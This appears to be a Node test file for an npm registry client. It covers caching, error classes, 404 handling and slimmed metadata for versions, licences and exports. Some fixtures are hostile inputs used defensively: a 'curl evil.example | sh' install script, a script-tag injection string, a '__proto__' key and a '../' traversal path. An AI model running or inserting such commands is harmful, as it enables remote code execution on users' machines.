// Covers the npm registry client: one request per name, 404 as not found,
// and the split between run-wide and per-name failures (ADR-0015).
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';

import { REGISTRY_URL, TIMEOUT_MS, RegistryError, createRegistryClient } from '../lib/registry.mjs';

const BASE = 'https://registry.example.test';

/**
 * @typedef {object} Call
 * @property {URL} url
 * @property {RequestInit} init
 */

/**
 * Returns a fake fetch that records each call and answers through a router.
 * @param {(call: Call) => Response | Promise<Response>} route
 */
function fakeFetch(route) {
  /** @type {Call[]} */
  const calls = [];
  const fetch = async (/** @type {any} */ input, init = {}) => {
    const call = { url: new URL(String(input)), init };
    calls.push(call);
    return route(call);
  };
  return { fetch, calls };
}

/**
 * @param {unknown} body
 * @param {number} [status]
 */
function json(body, status = 200) {
  return new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } });
}

/** @param {number} status */
const statusOnly = (status) => new Response('nope', { status });

const packumentBody = { name: 'a', versions: { '1.0.0': { name: 'a' } }, time: { '1.0.0': '2020-01-01T00:00:00.000Z' } };

describe('REQ-025 registry client', () => {
  it('exports the registry URL and the timeout', () => {
    assert.equal(REGISTRY_URL, 'https://registry.npmjs.org');
    assert.equal(TIMEOUT_MS, 30000);
  });

  it('defaults the base to the public npm registry', async () => {
    const { fetch, calls } = fakeFetch(() => json(packumentBody));
    await createRegistryClient({ fetch }).packument('a');
    assert.equal(calls[0].url.origin, REGISTRY_URL);
  });

  it('uses a custom url base', async () => {
    const { fetch, calls } = fakeFetch(() => json(packumentBody));
    await createRegistryClient({ fetch, url: BASE }).packument('a');
    assert.equal(calls[0].url.href, `${BASE}/a`);
  });

  it('sends one request per name and encodes a scoped name', async () => {
    const { fetch, calls } = fakeFetch(() => json(packumentBody));
    const client = createRegistryClient({ fetch, url: BASE });
    const [first, second, scoped] = await Promise.all([
      client.packument('a'),
      client.packument('a'),
      client.packument('@s/b'),
    ]);
    const later = await client.packument('a');
    assert.equal(calls.length, 2);
    assert.deepEqual(
      calls.map((call) => call.url.pathname),
      ['/a', '/@s%2Fb'],
    );
    assert.deepEqual(first, { found: true, versions: { '1.0.0': { dist: {}, provenance: false, repository: null, directory: null, deprecated: false, installScripts: null, publisher: null, unpackedSize: null, dependencies: [], standalone: false, license: null, main: null, exportsEntries: [] } }, time: packumentBody.time, maintainers: null });
    assert.equal(second, first);
    assert.equal(later, first);
    assert.equal(scoped.found, true);
  });

  it('sends only an Accept header and a timeout signal', async () => {
    const { fetch, calls } = fakeFetch(() => json(packumentBody));
    await createRegistryClient({ fetch, url: BASE }).packument('a');
    const { init } = calls[0];
    assert.equal(init.method, 'GET');
    const headers = new Headers(init.headers);
    assert.equal(headers.get('accept'), 'application/json');
    assert.equal(headers.has('authorization'), false);
    assert.deepEqual([...headers.keys()], ['accept']);
    assert.ok(init.signal instanceof AbortSignal);
    assert.equal(init.signal.aborted, false);
  });

  it('resolves a 404 to not found and discards the body', async () => {
    const response = statusOnly(404);
    const { fetch } = fakeFetch(() => response);
    const result = await createRegistryClient({ fetch, url: BASE }).packument('missing');
    assert.deepEqual(result, { found: false });
    assert.equal(response.body?.locked ?? false, false);
    await assert.rejects(response.text());
  });

  it('replaces versions and time that are not plain objects with empty objects', async () => {
    const bodies = [
      { versions: null, time: [] },
      { versions: 'x', time: 5 },
      {},
    ];
    let i = 0;
    const { fetch } = fakeFetch(() => json(bodies[i++]));
    const client = createRegistryClient({ fetch, url: BASE });
    for (const name of ['a', 'b', 'c']) {
      assert.deepEqual(await client.packument(name), { found: true, versions: {}, time: {}, maintainers: null });
    }
  });
});

describe('REQ-025 registry client failures', () => {
  it('rejects a 403 for one name, then fails the run on a 503', async () => {
    const statuses = { '/a': 403, '/b': 503 };
    const { fetch, calls } = fakeFetch((call) => statusOnly(statuses[/** @type {'/a'} */ (call.url.pathname)] ?? 200));
    const client = createRegistryClient({ fetch, url: BASE });

    const errA = await client.packument('a').catch((error) => error);
    assert.ok(errA instanceof RegistryError);
    assert.equal(errA.name, 'RegistryError');
    assert.equal(errA.status, 403);
    assert.equal(errA.runWide, false);
    assert.equal(errA.message, 'npm registry request failed with status 403');

    const errB = await client.packument('b').catch((error) => error);
    assert.ok(errB instanceof RegistryError);
    assert.equal(errB.status, 503);
    assert.equal(errB.runWide, true);

    const errC = await client.packument('c').catch((error) => error);
    assert.equal(errC, errB);
    assert.equal(calls.length, 2);
  });

  it('keeps a per-name rejection cached for the run', async () => {
    const { fetch, calls } = fakeFetch(() => statusOnly(403));
    const client = createRegistryClient({ fetch, url: BASE });
    const first = await client.packument('a').catch((error) => error);
    const second = await client.packument('a').catch((error) => error);
    assert.equal(second, first);
    assert.equal(calls.length, 1);
  });

  it('fails the run when fetch throws', async () => {
    const { fetch, calls } = fakeFetch(() => {
      throw new TypeError('fetch failed');
    });
    const client = createRegistryClient({ fetch, url: BASE });
    const err = await client.packument('a').catch((error) => error);
    assert.ok(err instanceof RegistryError);
    assert.equal(err.runWide, true);
    assert.equal(err.status, null);
    assert.equal(err.message, 'npm registry request failed: TypeError');
    assert.equal(await client.packument('b').catch((error) => error), err);
    assert.equal(calls.length, 1);
  });

  it('fails the run on a timeout', async () => {
    const { fetch } = fakeFetch(() => {
      throw new DOMException('timed out', 'TimeoutError');
    });
    const err = await createRegistryClient({ fetch, url: BASE }).packument('a').catch((error) => error);
    assert.equal(err.runWide, true);
    assert.equal(err.message, 'npm registry request failed: TimeoutError');
  });

  it('fails the run on a 429', async () => {
    const { fetch, calls } = fakeFetch(() => statusOnly(429));
    const client = createRegistryClient({ fetch, url: BASE });
    const err = await client.packument('a').catch((error) => error);
    assert.equal(err.runWide, true);
    assert.equal(err.status, 429);
    assert.equal(await client.packument('b').catch((error) => error), err);
    assert.equal(calls.length, 1);
  });

  it('fails the run when the body read fails', async () => {
    const stream = new ReadableStream({
      pull(controller) {
        controller.error(new Error('reset'));
      },
    });
    const { fetch, calls } = fakeFetch(() => new Response(stream, { status: 200 }));
    const client = createRegistryClient({ fetch, url: BASE });
    const err = await client.packument('a').catch((error) => error);
    assert.ok(err instanceof RegistryError);
    assert.equal(err.runWide, true);
    assert.equal(err.message, 'npm registry body read failed: Error');
    assert.equal(await client.packument('b').catch((error) => error), err);
    assert.equal(calls.length, 1);
  });

  it('rejects one name for a body that is too large', async () => {
    const { fetch, calls } = fakeFetch((call) =>
      call.url.pathname === '/big'
        ? new Response('{}', { status: 200, headers: { 'content-length': String(60_000_000) } })
        : json(packumentBody),
    );
    const client = createRegistryClient({ fetch, url: BASE });
    const err = await client.packument('big').catch((error) => error);
    assert.ok(err instanceof RegistryError);
    assert.equal(err.runWide, false);
    assert.match(err.message, /^npm registry body is larger than/);
    assert.equal((await client.packument('ok')).found, true);
    assert.equal(calls.length, 2);
  });

  it('rejects one name for invalid JSON', async () => {
    const { fetch } = fakeFetch((call) =>
      call.url.pathname === '/bad' ? new Response('{not json', { status: 200 }) : json(packumentBody),
    );
    const client = createRegistryClient({ fetch, url: BASE });
    const err = await client.packument('bad').catch((error) => error);
    assert.ok(err instanceof RegistryError);
    assert.equal(err.runWide, false);
    assert.equal(err.message, 'npm registry returned a body that is not a JSON object');
    assert.equal((await client.packument('ok')).found, true);
  });

  for (const [label, body] of [
    ['null', null],
    ['an array', [1]],
    ['a number', 7],
  ]) {
    it(`rejects one name for a JSON body that is ${label}`, async () => {
      const { fetch } = fakeFetch((call) => (call.url.pathname === '/odd' ? json(body) : json(packumentBody)));
      const client = createRegistryClient({ fetch, url: BASE });
      const err = await client.packument('odd').catch((error) => error);
      assert.ok(err instanceof RegistryError);
      assert.equal(err.runWide, false);
      assert.equal(err.status, 200);
      assert.equal(err.message, 'npm registry returned a body that is not a JSON object');
      assert.equal((await client.packument('ok')).found, true);
    });
  }

  it('never puts the URL in a message', async () => {
    const { fetch } = fakeFetch(() => statusOnly(418));
    const err = await createRegistryClient({ fetch, url: BASE }).packument('a').catch((error) => error);
    assert.equal(err.message.includes(BASE), false);
    assert.equal(err.message.includes('registry.example'), false);
  });
});

describe('REQ-025 registry client review fixes', () => {
  it('keeps serving cached answers after a run-wide failure, and rejects only new names', async () => {
    const { fetch, calls } = fakeFetch(({ url }) => (url.pathname === '/a' ? json(packumentBody) : statusOnly(503)));
    const client = createRegistryClient({ fetch, url: BASE });

    await client.packument('a');
    await assert.rejects(client.packument('b'), RegistryError);

    assert.equal((await client.packument('a')).found, true);
    await assert.rejects(client.packument('c'), RegistryError);
    assert.equal(calls.length, 2);
  });

  it('keeps only the dist hashes of each version and the string dates', async () => {
    const body = {
      versions: {
        '1.0.0': { name: 'a', readme: 'x'.repeat(1000), dist: { integrity: 'sha512-AA==', shasum: 'ab'.repeat(20), tarball: 't' } },
        '2.0.0': { dist: { integrity: 5 } },
        '3.0.0': 'not an object',
      },
      time: { created: '2020-01-01T00:00:00.000Z', '1.0.0': '2020-01-02T00:00:00.000Z', bad: 7 },
    };
    const { fetch } = fakeFetch(() => json(body));
    const client = createRegistryClient({ fetch, url: BASE });

    assert.deepEqual(await client.packument('a'), {
      found: true,
      versions: {
        '1.0.0': { dist: { integrity: 'sha512-AA==', shasum: 'ab'.repeat(20) }, provenance: false, repository: null, directory: null, deprecated: false, installScripts: null, publisher: null, unpackedSize: null, dependencies: [], standalone: false, license: null, main: null, exportsEntries: [] },
        '2.0.0': { dist: {}, provenance: false, repository: null, directory: null, deprecated: false, installScripts: null, publisher: null, unpackedSize: null, dependencies: [], standalone: false, license: null, main: null, exportsEntries: [] },
      },
      time: { created: '2020-01-01T00:00:00.000Z', '1.0.0': '2020-01-02T00:00:00.000Z' },
      maintainers: null,
    });
  });
});

describe('REQ-036 provenance wiring: slim cache', () => {
  it('AC-2 keeps the provenance mark and the repository URL of each version', async () => {
    const body = {
      versions: {
        '1.0.0': {
          dist: { attestations: { url: 'u', provenance: { predicateType: 'https://slsa.dev/provenance/v1' } } },
          repository: { type: 'git', url: 'git+https://github.com/acme/a.git' },
        },
        '1.1.0': {
          dist: { attestations: { url: 'u', provenance: { predicateType: 'https://slsa.dev/provenance/v0.2' } } },
          repository: 'acme/a',
        },
        '1.2.0': { dist: { attestations: { url: 'u', provenance: { predicateType: 'https://example.com/other' } } } },
        '1.3.0': { dist: { attestations: 'yes' }, repository: { url: 7 } },
      },
    };
    const { fetch } = fakeFetch(() => json(body));
    const client = createRegistryClient({ fetch, url: BASE });
    const { versions } = await client.packument('a');

    assert.deepEqual(
      Object.fromEntries(Object.entries(versions).map(([v, m]) => [v, [m.provenance, m.repository]])),
      {
        '1.0.0': [true, 'git+https://github.com/acme/a.git'],
        '1.1.0': [true, 'acme/a'],
        '1.2.0': [false, null],
        '1.3.0': [false, null],
      },
    );
  });
});

describe('REQ-040 source diff wiring: slim cache', () => {
  it('keeps the repository directory of each version, or null', async () => {
    const body = {
      versions: {
        '1.0.0': { dist: {}, repository: { type: 'git', url: 'u', directory: 'packages/a' } },
        '1.1.0': { dist: {}, repository: { url: 'u', directory: 7 } },
        '1.2.0': { dist: {}, repository: 'acme/a' },
      },
    };
    const { fetch } = fakeFetch(() => json(body));
    const { versions } = await createRegistryClient({ fetch, url: BASE }).packument('a');

    assert.deepEqual(
      Object.fromEntries(Object.entries(versions).map(([v, m]) => [v, m.directory])),
      { '1.0.0': 'packages/a', '1.1.0': null, '1.2.0': null },
    );
  });
});

describe('REQ-042 registry status: slim cache', () => {
  it('AC-1 keeps a deprecation mark per version', async () => {
    const body = {
      versions: {
        '1.0.0': { dist: {}, deprecated: 'use x' },
        '1.1.0': { dist: {}, deprecated: '' },
        '1.2.0': { dist: {}, deprecated: true },
        '1.3.0': { dist: {} },
      },
    };
    const { fetch } = fakeFetch(() => json(body));
    const { versions } = await createRegistryClient({ fetch, url: BASE }).packument('a');
    assert.deepEqual(
      Object.fromEntries(Object.entries(versions).map(([v, m]) => [v, m.deprecated])),
      { '1.0.0': true, '1.1.0': false, '1.2.0': false, '1.3.0': false },
    );
  });

  it('AC-2 keeps the maintainer count, or null', async () => {
    const two = { versions: {}, maintainers: [{ name: 'a' }, { name: 'b' }] };
    const none = { versions: {}, maintainers: 'a' };
    let answer = two;
    const { fetch } = fakeFetch(() => json(answer));
    const client = createRegistryClient({ fetch, url: BASE });
    assert.equal((await client.packument('two')).maintainers, 2);
    answer = none;
    assert.equal((await client.packument('none')).maintainers, null);
  });

  it('AC-3 keeps no copy of the deprecation text', async () => {
    const text = '<script>alert(1)</script> **bold** [x](http://evil)';
    const { fetch } = fakeFetch(() => json({ versions: { '1.0.0': { dist: {}, deprecated: text } } }));
    const packument = await createRegistryClient({ fetch, url: BASE }).packument('a');
    assert.ok(!JSON.stringify(packument).includes('alert'));
    assert.equal(packument.versions['1.0.0'].deprecated, true);
  });
});

describe('REQ-045 registry release fields: slim cache', () => {
  const read = async (versions) => {
    const { fetch } = fakeFetch(() => json({ versions }));
    return (await createRegistryClient({ fetch, url: BASE }).packument('a')).versions;
  };

  it('AC-1 keeps a digest of the install scripts, or null', async () => {
    const versions = await read({
      '1.0.0': { dist: {}, scripts: { postinstall: 'node x.js' } },
      '1.0.1': { dist: {}, scripts: { test: 'node --test' } },
      '1.0.2': { dist: {}, scripts: { postinstall: 'node y.js' } },
      '1.0.3': { dist: {}, scripts: { preinstall: '  ', install: 7 } },
      '1.0.4': { dist: {}, scripts: 'node x.js' },
    });
    assert.match(versions['1.0.0'].installScripts, /^[0-9a-f]{64}$/);
    assert.notEqual(versions['1.0.0'].installScripts, versions['1.0.2'].installScripts);
    assert.equal(versions['1.0.1'].installScripts, null);
    assert.equal(versions['1.0.3'].installScripts, null);
    assert.equal(versions['1.0.4'].installScripts, null);
  });

  it('tells apart the same text under different script names', async () => {
    const versions = await read({
      '1.0.0': { dist: {}, scripts: { preinstall: 'node x.js' } },
      '1.0.1': { dist: {}, scripts: { postinstall: 'node x.js' } },
    });
    assert.notEqual(versions['1.0.0'].installScripts, versions['1.0.1'].installScripts);
  });

  it('AC-2 keeps the publisher, the unpacked size, and the sorted dependency names', async () => {
    const versions = await read({
      '1.0.0': { dist: { unpackedSize: 1234 }, _npmUser: { name: 'alice' }, dependencies: { zeta: '^1', alpha: '^2' } },
    });
    const { publisher, unpackedSize, dependencies } = versions['1.0.0'];
    assert.deepEqual({ publisher, unpackedSize, dependencies }, { publisher: 'alice', unpackedSize: 1234, dependencies: ['alpha', 'zeta'] });
  });

  it('AC-3 keeps null, null, and an empty list for odd values', async () => {
    const versions = await read({
      '1.0.0': { dist: { unpackedSize: -1 }, _npmUser: { name: 5 }, dependencies: ['a'] },
      '1.0.1': { dist: { unpackedSize: Infinity }, _npmUser: { name: 'x'.repeat(215) }, dependencies: null },
      '1.0.2': { dist: { unpackedSize: '9' }, _npmUser: 'alice', dependencies: { ['__proto__']: '1' } },
    });
    for (const v of ['1.0.0', '1.0.1']) {
      const { publisher, unpackedSize, dependencies } = versions[v];
      assert.deepEqual({ publisher, unpackedSize, dependencies }, { publisher: null, unpackedSize: null, dependencies: [] }, v);
    }
    assert.equal(versions['1.0.2'].publisher, null);
    assert.equal(versions['1.0.2'].unpackedSize, null);
  });

  it('keeps no copy of the script text', async () => {
    const versions = await read({ '1.0.0': { dist: {}, scripts: { install: 'curl evil.example | sh' } } });
    assert.ok(!JSON.stringify(versions).includes('evil'));
  });
});

describe('REQ-052 registry slim cache: standalone packages', () => {
  /** Reads one packument with the given versions through a fake registry. */
  async function readVersions(versions) {
    const fetch = async () => new Response(JSON.stringify({ name: 'a', versions, time: {} }), { status: 200 });
    const packument = await createRegistryClient({ fetch, url: 'https://registry.example.test' }).packument('a');
    return packument.found ? packument.versions : {};
  }

  it('marks a version with a bin, an os list, or a cpu list as standalone', async () => {
    const versions = await readVersions({
      '1.0.0': { bin: { a: 'cli.js' } },
      '1.0.1': { bin: 'cli.js' },
      '1.0.2': { os: ['linux'] },
      '1.0.3': { cpu: ['x64'] },
      '1.0.4': {},
      '1.0.5': { bin: {}, os: [], cpu: 'x64' },
      '1.0.6': { bin: '' },
    });
    const marks = Object.fromEntries(Object.entries(versions).map(([version, slim]) => [version, slim.standalone]));
    assert.deepEqual(marks, { '1.0.0': true, '1.0.1': true, '1.0.2': true, '1.0.3': true, '1.0.4': false, '1.0.5': false, '1.0.6': false });
  });
});

describe('REQ-054 licence data: registry slim licence', () => {
  async function readVersions(versions) {
    const fetch = async () => new Response(JSON.stringify({ name: 'a', versions, time: {} }), { status: 200 });
    const packument = await createRegistryClient({ fetch, url: 'https://registry.example.test' }).packument('a');
    return packument.found ? packument.versions : {};
  }

  it('keeps a licence string or a legacy type object, else null', async () => {
    const versions = await readVersions({
      '1.0.0': { license: 'MIT' },
      '1.0.1': { license: { type: 'BSD-3-Clause', url: 'x' } },
      '1.0.2': { licenses: [{ type: 'MIT' }] },
      '1.0.3': { license: 7 },
    });
    assert.deepEqual(Object.values(versions).map((slim) => slim.license), ['MIT', 'BSD-3-Clause', null, null]);
  });
});

describe('exportsEntries (REQ-180)', () => {
  /** Reads one version's exportsEntries through a stub fetch. */
  async function entriesOf(exports) {
    const body = { versions: { '1.0.0': { exports } } };
    const client = createRegistryClient({ fetch: async () => new Response(JSON.stringify(body), { status: 200 }) });
    return (await client.packument('demo')).versions['1.0.0'].exportsEntries;
  }
  it('reads a string export', async () => assert.deepEqual(await entriesOf('./dist/a.js'), ['dist/a.js']));
  it('reads the root conditions in order, nested, with no repeats', async () => {
    const exports = { '.': { types: './a.d.ts', browser: './b.js', import: { node: './m.mjs', default: './m.js' }, require: './c.cjs', default: './b.js' }, './x': './x.js' };
    assert.deepEqual(await entriesOf(exports), ['b.js', 'm.mjs', 'm.js', 'c.cjs']);
  });
  it('reads conditions with no subpath keys', async () => assert.deepEqual(await entriesOf({ import: './i.js', require: './r.js' }), ['i.js', 'r.js']));
  it('keeps at most 4 paths', async () => {
    const exports = { browser: './1.js', import: './2.js', require: './3.js', node: './4.js', default: './5.js' };
    assert.deepEqual(await entriesOf(exports), ['1.js', '2.js', '3.js', '4.js']);
  });
  it('follows conditions 4 levels deep, and no deeper', async () => {
    assert.deepEqual(await entriesOf({ '.': { import: { node: { default: { browser: './d4.js' } } } } }), ['d4.js']);
    assert.deepEqual(await entriesOf({ '.': { import: { node: { default: { browser: { import: './d5.js' } } } } } }), []);
    assert.deepEqual(await entriesOf({ import: { node: { default: { browser: './s4.js' } } } }), ['s4.js']);
    assert.deepEqual(await entriesOf({ import: { node: { default: { browser: { import: './s5.js' } } } } }), []);
  });
  it('skips an array target among the conditions', async () => {
    assert.deepEqual(await entriesOf({ '.': { import: ['./a.js'], default: './b.js' } }), ['b.js']);
  });
  it('keeps nothing for a bad shape, a long path, or a path outside the package', async () => {
    assert.deepEqual(await entriesOf(null), []);
    assert.deepEqual(await entriesOf({ './x': './x.js' }), []);
    assert.deepEqual(await entriesOf('./' + 'a'.repeat(300)), []);
    assert.deepEqual(await entriesOf('../up.js'), []);
    assert.deepEqual(await entriesOf(['./a.js']), []);
  });
});
